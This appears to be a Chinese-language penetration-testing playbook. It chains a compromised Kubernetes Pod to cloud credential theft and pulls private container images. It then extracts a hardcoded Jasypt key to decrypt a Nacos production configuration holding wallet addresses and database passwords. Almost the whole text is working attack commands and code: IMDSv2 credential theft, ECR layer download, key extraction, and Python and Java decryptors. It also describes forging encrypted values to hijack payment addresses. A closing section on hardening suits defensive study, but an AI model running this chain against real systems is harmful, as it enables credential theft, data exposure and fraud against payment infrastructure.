# 生产 Java 镜像硬编码 Jasypt 主密钥 → 解密 Nacos production 全部 ENC 密文

## 0. 适用与链路总览
```
命令执行入口（网关 Pod）
  → IMDSv2 取节点实例角色临时凭据
  → ECR: BatchGetImage / GetDownloadUrlForLayer 拉私有镜像 app 层
  → 解 BOOT-INF/lib/*.jar，strings / javap 定位 JasyptUtils 常量
  → 用 class 里的算法参数（jasypt 1.9.3 语义）离线解密 Nacos 的 ENC(...)
  → 得收款地址 / DB 账号口令（配置密文 = 明文）
```

## 1. 取云凭据（以 IMDSv2 为例）
```bash
TOKEN=$(curl -s -X PUT "http://169.254.169.254/latest/api/token" \
  -H "X-aws-ec2-metadata-token-ttl-seconds: 21600")
ROLE=$(curl -s -H "X-aws-ec2-metadata-token: $TOKEN" \
  http://169.254.169.254/latest/meta-data/iam/security-credentials/)
curl -s -H "X-aws-ec2-metadata-token: $TOKEN" \
  http://169.254.169.254/latest/meta-data/iam/security-credentials/$ROLE
# 返回 AccessKeyId / SecretAccessKey / Token / Expiration
```
> 内网无直连路由时，在已控 Pod 内用 `bash /dev/tcp` 手搓 HTTP/1.0 请求；执行机有系统代理务必 `--noproxy '*'`，否则代理页会给假 200。
> 实例角色的临时凭据可直接 `AWS_ACCESS_KEY_ID / AWS_SECRET_ACCESS_KEY / AWS_SESSION_TOKEN` 导出给 aws cli 或 boto3。

## 2. 确认私有仓里有业务镜像并取 app 层
```bash
aws ecr batch-get-image --region <REGION> \
  --repository-name jtp/auth-service --image-ids imageTag=test \
  --query 'images[0].imageManifest' --output text
aws ecr batch-get-image --region <REGION> \
  --repository-name jtp/edge-service --image-ids imageTag=test \
  --query 'images[0].imageManifest' --output text
```
判据：manifest 200，layers 里出现体积最大的一层（185MB / 125MB 量级 = app.jar 层）。

取下载地址并拉层：
```bash
aws ecr get-download-url-for-layer --region <REGION> \
  --repository-name jtp/auth-service --layer-digest sha256:<APP_LAYER_DIGEST> \
  --query 'downloadUrl' --output text
curl -sS --noproxy '*' -o layer.tgz "<downloadUrl>"   # 预签名，1h 过期
tar -xzf layer.tgz && ls -la                          # 得 /app.jar
```

boto3 等价写法（便于脚本化）：
```python
import boto3
ecr = boto3.client('ecr', region_name='<REGION>')
r = ecr.batch_get_image(repositoryName='jtp/auth-service',
                        imageIds=[{'imageTag': 'test'}])
digest = r['images'][0]['imageDigest']
layer = max(r['images'][0]['layers'], key=lambda x: x['size'])
url = ecr.get_download_url_for_layer(repositoryName='jtp/auth-service',
                                     layerDigest=layer['layerDigest'])['downloadUrl']
```

## 3. 从镜像里挖出硬编码密钥
fat JAR 结构：
```
app.jar
└─ BOOT-INF/lib/wallet-common-core-1.0-SNAPSHOT.jar
   └─ com/abg/common/core/utils/JasyptUtils.class
```
```bash
unzip -p app.jar BOOT-INF/lib/wallet-common-core-1.0-SNAPSHOT.jar > wcc.jar
unzip -p wcc.jar com/abg/common/core/utils/JasyptUtils.class | strings -a \
  | grep -E '[A-Za-z0-9+/=]{24,}'
# 命中形态：
#   32 位常量 A   → jasypt 主密钥（<REDACTED-JASYPT-KEY>）
#   32 位常量 B   → 备用/历史密钥（一并试，样本自证用得上）
#   明文 JSON     → [{"type":"MMS","walletType":"USDT","walletProto":"TRC20",
#                     "walletAddr":"<REDACTED-MMS-ADDR>"},
#                    {"type":"MCH", … "walletAddr":"<REDACTED-MCH-ADDR>"}]
```
反编译确认算法参数，别凭经验猜：
```bash
mkdir -p x && cd x && unzip -o ../wcc.jar 'com/abg/common/core/utils/JasyptUtils.class'
javap -p -c -constants com.abg.common.core.utils.JasyptUtils
```
本次实证的字节码形态（jasypt 1.9.x 工具类）：
```
encryptPwd / decryptPwd:
  new org/jasypt/util/text/AES256TextEncryptor
  setPassword(String)
  encrypt(String) / decrypt(String)
```
即 **AES256TextEncryptor = PBEWithHMACSHA512AndAES_256 + 1000 次迭代 + 16B 随机 salt + 16B IV**。
> 关键：**用镜像里自带的 jasypt 版本**。1.9.2 默认是 PBEWithMD5AndDES，1.9.3 默认才是 PBEWITHHMACSHA512ANDAES_256；版本/参数错一位就 BadPadding。

## 4. 拿 Nacos 的 ENC 密文
Nacos `/nacos/v1/cs/configs?dataId=…&group=…&tenant=<namespace>` 返回形如：
```
sys.receive.usdt=ENC(AbCdEf…)
payUser2=ENC(…)
historyUser=ENC(…)
```
（Nacos auth_enabled=false 时可匿名列举 namespace/configs；写法见 kb 39771）
目标命名空间/配置定位：业务服务名 → `<namespace>`（如 lianfu-app）→ dataId 如 `pay-service` → 配置项 `sys.receive.usdt`。

## 5. 离线解密

### 5a. 纯 Python（推荐，无需 JVM）
jasypt 1.9.3 AES256TextEncryptor 的密文布局：`base64( salt[16] || IV[16] || AES-256-CBC(明文, PKCS7) )`，
密钥 = `PBKDF2-HMAC-SHA512(password, salt, 1000)` 取 32B。

```python
import base64, hashlib, sys
from Crypto.Cipher import AES
from Crypto.Util.Padding import unpad

def jasypt_decrypt(enc_b64: str, password: str) -> str:
    ct = base64.b64decode(enc_b64)
    salt, iv, body = ct[:16], ct[16:32], ct[32:]
    key = hashlib.pbkdf2_hmac('sha512', password.encode(), salt, 1000, dklen=32)
    return unpad(AES.new(key, AES.MODE_CBC, iv).decrypt(body), 16).decode()

if __name__ == '__main__':
    # 用法: python3 dec.py '<ENC 内部 base64>' '<主密钥>'
    print(jasypt_decrypt(sys.argv[1], sys.argv[2]))
```
```bash
pip install pycryptodome
python3 dec.py '<ENC_BODY>' '<REDACTED-JASYPT-KEY>'
```

**参数自证（先做这步）**：class 常量池里通常还带一段样本密文（base64，形如 `lrJjRRqM…2jiU=`）。
先用**备用密钥**解它，应得到 32 位可打印串；能解出即证明 salt/IV 布局、PBKDF2 轮数、AES 模式全部取对，
此时再解真实配置若失败才是密钥问题。

### 5b. Java（用镜像自带 jasypt jar）
```java
import org.jasypt.encryption.pbe.StandardPBEStringEncryptor;
import org.jasypt.iv.RandomIvGenerator;

public class Dec {
  static String dec(String enc, String pw) {
    StandardPBEStringEncryptor e = new StandardPBEStringEncryptor();
    e.setAlgorithm("PBEWITHHMACSHA512ANDAES_256");
    e.setIvGenerator(new RandomIvGenerator());
    e.setKeyObtentionIterations(1000);
    e.setPassword(pw);
    return e.decrypt(enc);          // 传 ENC(...) 内部 base64，不含 ENC()
  }
  public static void main(String[] a) { System.out.println(dec(a[0], a[1])); }
}
```
```bash
javac -cp 'BOOT-INF/lib/*' Dec.java && java -cp 'BOOT-INF/lib/*:.' Dec '<ENC_BODY>' '<KEY>'
```

### 5c. 产出形态（本次实证，已脱敏）
```
sys.receive.usdt = [{"type":"MMS","walletType":"USDT","walletProto":"TRC20",
                     "walletAddr":"<REDACTED-MMS-ADDR>"},
                    {"type":"MCH", … "walletAddr":"<REDACTED-MCH-ADDR>"}]
historyUser 的 DB 口令 = <REDACTED>
payUser2    的 DB 口令 = <REDACTED>
```
**判据**：返回合法 JSON（与 class 内硬编码的明文 JSON 逐字一致）/ 合法用户名+口令串，无 BadPadding、无乱码。
由于加密是对称且密钥已知，**可反向自造任意明文的合法 ENC 并写回配置**（对方 Nacos 匿名可写时即可落地为充值地址劫持；写回属破坏性操作，测试须先取得授权并回滚）。

## 6. 影响面自证（只读）
- 链上只读核对收款地址是否在营：`GET https://api.trongrid.io/v1/accounts/<ADDR>` → 余额非零、USDT 量级合理；
- 交叉核对业务侧订单实际下发的 `receiveAddr` 是否等于解出的 MMS 地址（本次逐字一致 → 解密链闭环）；
- DB 凭据只做**只读登录/连通性**验证，不写入、不建表。

## 7. 失败时的常见原因
| 现象 | 原因 |
|---|---|
| `BadPaddingException` / 乱码 | 主密钥错；或算法/迭代/IV 生成器与镜像内 class 不一致（尤其 jasypt 1.9.x ↔ 3.x） |
| 同密钥解别的品牌 ENC 全 BadPadding | 各品牌/租户**独立口令**，必须从对应镜像重新取常量，不要复用 |
| `RepositoryNotFound` / 403 | 仓库名或 region 错；或节点角色只有部分仓库授权（本次 jtp/pay-service、jtp/mms-service 即不存在） |
| `unzip: cannot find wallet-common-core` | 该服务没引公共 jar，换 edge-service/auth-service 等镜像，或整层 `grep -ra` 常量 |
| 只拿到 test tag，不敢断定生产受影响 | 以「能否解出 production 命名空间 ENC」为准；能解即生产受影响，不能解则降级 |
| 下载层卡住/超时 | ECR 下载地址是 S3 预签名，走代理会断：`--noproxy '*'`，且 1h 过期要重取 |

## 8. 加固视角（汇报用）
- 主密钥不应编译进制品：用 KMS / Secrets Manager，或 `jasypt.encryptor.password` 由环境注入；
- 私有镜像仓权限最小化：Pod 角色的 ECR 读权限本身就是横向弹药；
- Nacos 必须 `auth_enabled=true`，匿名不可列举/不可写；
- 配置内 ENC 密文泄露等价于明文（对称密钥在手），应按凭据泄露处置（轮换收款地址校验、轮换 DB 口令）。